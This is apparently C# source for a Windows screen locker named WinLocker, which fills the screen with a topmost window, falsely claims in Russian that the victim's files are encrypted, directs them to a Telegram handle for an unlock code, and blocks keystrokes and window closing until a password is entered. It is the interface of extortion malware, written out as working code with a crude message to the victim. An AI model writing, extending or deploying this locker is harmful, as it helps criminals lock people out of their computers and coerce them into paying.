using System;
using System.Drawing;
using System.Windows.Forms;

namespace WinLocker;

class LockerForm : Form
{
    readonly TextBox _input;
    readonly Label   _warn;
    readonly string  _host = Environment.MachineName;
    readonly Font    _mono = new("Consolas", 10, FontStyle.Regular);

    public LockerForm()
    {
        FormBorderStyle = FormBorderStyle.None;
        WindowState     = FormWindowState.Maximized;
        TopMost         = true;
        BackColor       = Color.FromArgb(0, 0, 170);
        ShowInTaskbar   = false;
        StartPosition   = FormStartPosition.Manual;
        Bounds          = Screen.PrimaryScreen.Bounds;
        KeyPreview      = true;
        DoubleBuffered  = true;

        var center = new TableLayoutPanel
        {
            Dock        = DockStyle.Fill,
            ColumnCount = 1,
            RowCount    = 7,
            BackColor   = Color.FromArgb(0, 0, 170),
        };
        for (int i = 0; i < 7; i++) center.RowStyles.Add(new RowStyle(SizeType.Percent, 100f / 7));

        var title = MakeLabel("ВАШИ ФАЙЛЫ ЗАШИФРОВАНЫ!", Color.White, 14, FontStyle.Bold);
        var line1 = MakeLabel("zobi pizda, vvedi parol' slyha. za parolem v tg", Color.White, 10, FontStyle.Regular);
        var line2 = MakeLabel("кто бы получил код, напиши @Xelion (Telegram)", Color.White, 10, FontStyle.Regular);

        _input = new TextBox
        {
            Width        = 520,
            Font         = new Font("Consolas", 14, FontStyle.Bold),
            PasswordChar = '*',
            TextAlign    = HorizontalAlignment.Center,
            BackColor    = Color.White,
            ForeColor    = Color.Black,
            BorderStyle  = BorderStyle.FixedSingle,
            Anchor       = AnchorStyles.None
        };
        _input.KeyDown += OnKey;

        var hint = MakeLabel("ВВЕДИТЕ КОД РАЗБЛОКИРОВКИ:", Color.White, 10, FontStyle.Bold);

        _warn = MakeLabel("", Color.Yellow, 12, FontStyle.Bold);
        _warn.Visible = false;
        _warn.Text    = "ОБНАРУЖЕНА ПОПЫТКА ОБХОДА СИСТЕМЫ!";

        center.Controls.Add(title, 0, 1);
        center.Controls.Add(line1, 0, 2);
        center.Controls.Add(line2, 0, 3);
        center.Controls.Add(hint,  0, 4);
        center.Controls.Add(_input,0, 5);
        center.Controls.Add(_warn, 0, 6);

        Controls.Add(center);

        var bottom = new Label
        {
            Text      = "Current PC: " + _host,
            ForeColor = Color.White,
            Font      = _mono,
            Dock      = DockStyle.Bottom,
            Height    = 30,
            TextAlign = ContentAlignment.MiddleLeft,
            Padding   = new Padding(10, 0, 0, 0)
        };
        Controls.Add(bottom);

        var bottomRight = new Label
        {
            Text      = "Enter [Ввод]",
            ForeColor = Color.White,
            Font      = _mono,
            Dock      = DockStyle.Bottom,
            Height    = 30,
            TextAlign = ContentAlignment.MiddleRight,
            Padding   = new Padding(0, 0, 10, 0)
        };
        Controls.Add(bottomRight);

        Shown += (_, _) =>
        {
            TopMost = true;
            Activate();
            _input.Focus();
        };
    }

    static Label MakeLabel(string text, Color fg, float size, FontStyle style) => new()
    {
        Text      = text,
        ForeColor = fg,
        Font      = new Font("Consolas", size, style),
        AutoSize  = true,
        Anchor    = AnchorStyles.None,
        TextAlign = ContentAlignment.MiddleCenter,
        BackColor = Color.Transparent
    };

    protected override bool ProcessCmdKey(ref Message msg, Keys keyData)
    {
        if (keyData == Keys.Enter && _input.Focused) return false;

        var kc = keyData & Keys.KeyCode;
        if (_input.Focused &&
            (char.IsLetterOrDigit((char)kc) || kc == Keys.Back || kc == Keys.Enter))
            return false;

        Alarm();
        return true;
    }

    void OnKey(object sender, KeyEventArgs e)
    {
        if (e.KeyCode == Keys.Enter)
        {
            e.SuppressKeyPress = true;
            if (_input.Text == Program.PASSWORD)
            {
                Program.Unlock();
            }
            else
            {
                _input.Clear();
                Alarm();
            }
        }
    }

    void Alarm()
    {
        _warn.Visible  = true;
        _input.Enabled = false;
        KeyDown += Dismiss;
    }

    void Dismiss(object sender, KeyEventArgs e)
    {
        KeyDown -= Dismiss;
        _warn.Visible  = false;
        _input.Enabled = true;
        _input.Focus();
    }

    protected override void OnFormClosing(FormClosingEventArgs e)
    {
        if (!Program.Unlocked) e.Cancel = true;
        base.OnFormClosing(e);
    }
}
